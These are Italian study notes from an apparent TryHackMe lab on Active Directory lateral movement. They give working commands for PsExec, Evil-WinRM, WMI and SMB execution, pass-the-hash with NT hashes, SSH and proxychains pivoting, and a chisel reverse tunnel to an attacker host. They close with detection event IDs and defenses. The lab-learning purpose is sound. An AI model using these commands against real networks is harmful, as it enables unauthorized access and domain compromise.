# Movimento Laterale

> Da THM "Intro to AD Lateral Movement" (completa). Usare credenziali/hash/ticket validi per saltare da un host all'altro: da una workstation al dominio intero. "Non scassiniamo porte: entriamo con chiavi rubate."

**Prerequisiti:** credenziali valide (password/hash/ticket) + **admin locale** sul target (PsExec: scrittura su ADMIN$; WinRM: anche solo *Remote Management Users*).

## 1. Esecuzione remota

### PsExec (psexec.py) — shell SYSTEM, rumoroso
SMB → upload binario servizio → crea/avvia servizio Windows → shell come `NT AUTHORITY\SYSTEM`.

```bash
# Pre-check: verifica accesso admin (cerca "(Pwn3d!)")
nxc smb TARGET_IP -u jdoe -p 'Summer2026!'

# Shell SYSTEM sul target
psexec.py dominio/jdoe:'Summer2026!'@TARGET_IP
```
⚠️ Scrive su disco + crea servizio → **Event ID 7045** (nome servizio corto e random = firma di PsExec). Se fallisce: ADMIN$ non raggiungibile (445/firewall), no admin locale, SMB signing.

### Evil-WinRM — più stealth
Niente file su disco, niente servizi: solo logon di rete (4624 Type 3). Funziona anche per membri di **Remote Management Users** (non solo admin).

```bash
evil-winrm -i TARGET_IP -u jdoe -p 'Summer2026!'
evil-winrm -i TARGET_IP -u Administrator -H NT_HASH    # con hash (PtH)
```

### Altri metodi (stessa sintassi: `-hashes`, `-k`)

| Metodo | Tool | Come funziona | Rumore | Quando |
|--------|------|---------------|--------|--------|
| WMI | `wmiexec.py` | DCOM Win32_Process.Create | Basso (no servizio, no file) | PsExec bloccato/rilevato |
| SMBExec | `smbexec.py` | Servizio con cmd /c, output su file temp | Medio (7045, no binario) | AV blocca l'upload di PsExec |
| AtExec | `atexec.py` | Scheduled task one-shot via RPC | Medio | Task Scheduler consentito |
| RDP | `xfreerdp` | Sessione GUI (3389) | Alto (4624 Type 10) | Serve GUI |

## 2. Pass-the-Hash

L'NT hash **è** il segreto: con NTLM non serve la password. Solo gli **NT hash grezzi** (da mimikatz/secretsdump) funzionano — gli **Net-NTLMv2** (Responder) NO, sono artefatti challenge-response.

```bash
# Formato LM:NT — LM può restare vuoto
psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:NT_HASH Administrator@TARGET_IP
psexec.py -hashes :NT_HASH Administrator@TARGET_IP
```
Varianti Kerberos (room successive): **Pass-the-Ticket**, **Overpass-the-Hash** (NT hash → TGT; `whoami` mostra l'utente originale ma `klist` rivela l'identità iniettata).

## 3. Pivoting / Tunneling

Raggiungere segmenti di rete non direttamente accessibili tramite un host compromesso (es. WebServer con SSH).

```bash
# Local port forward: porta locale → un host:porta interno (es. RDP del DC)
ssh -L 13389:DC_IP:3389 jdoe@WEBSERVER_IP -N
xfreerdp /v:127.0.0.1:13389 /u:Administrator /p:'pass' /cert:ignore

# Dynamic forward: SOCKS proxy locale (qualunque destinazione)
ssh -f -D 1080 jdoe@WEBSERVER_IP -N

# /etc/proxychains.conf → ultima riga:
# socks4 127.0.0.1 1080

# Qualunque tool attraverso il pivot (anche PtH verso il DC!)
proxychains nxc smb DC_IP -u Administrator -H NT_HASH
proxychains psexec.py -hashes :NT_HASH dominio/Administrator@DC_IP
```
Browser: Firefox → proxy manuale SOCKS v4 `127.0.0.1:1080` → servizi web interni.

### Chisel (quando non c'è SSH: tunnel su HTTP)
```bash
chisel server --port 8080 --reverse                 # attaccante
chisel.exe client ATTACKER_IP:8080 R:1080:socks     # target Windows
```
Stesso SOCKS su 127.0.0.1:1080, ma attraversa firewall che permettono solo traffico web.

## 4. Catena completa del lab
PsExec su WRK (admin locale) → NT hash nel loot → PtH su SERVER1 → hash Domain Admin → SOCKS via WebServer → `proxychains psexec.py` sul DC. **Causa radice: stessa password admin locale riusata su più host.**

## 5. Difese
- **LAPS** (password admin locali uniche per host) — uccide il riuso
- Privilegi minimi (niente admin locali in giro)
- **SMB signing** · limitare/disabilitare NTLM (GPO Network Security)
- Firewall: bloccare SMB/RPC/WinRM **tra workstation** (consentire solo da jump host)
- Segmentazione di rete (il pivot non deve raggiungere il DC)
- Detection: **7045** (servizio installato = PsExec/SMBExec), 4624 Type 3 (rete) / Type 10 (RDP)
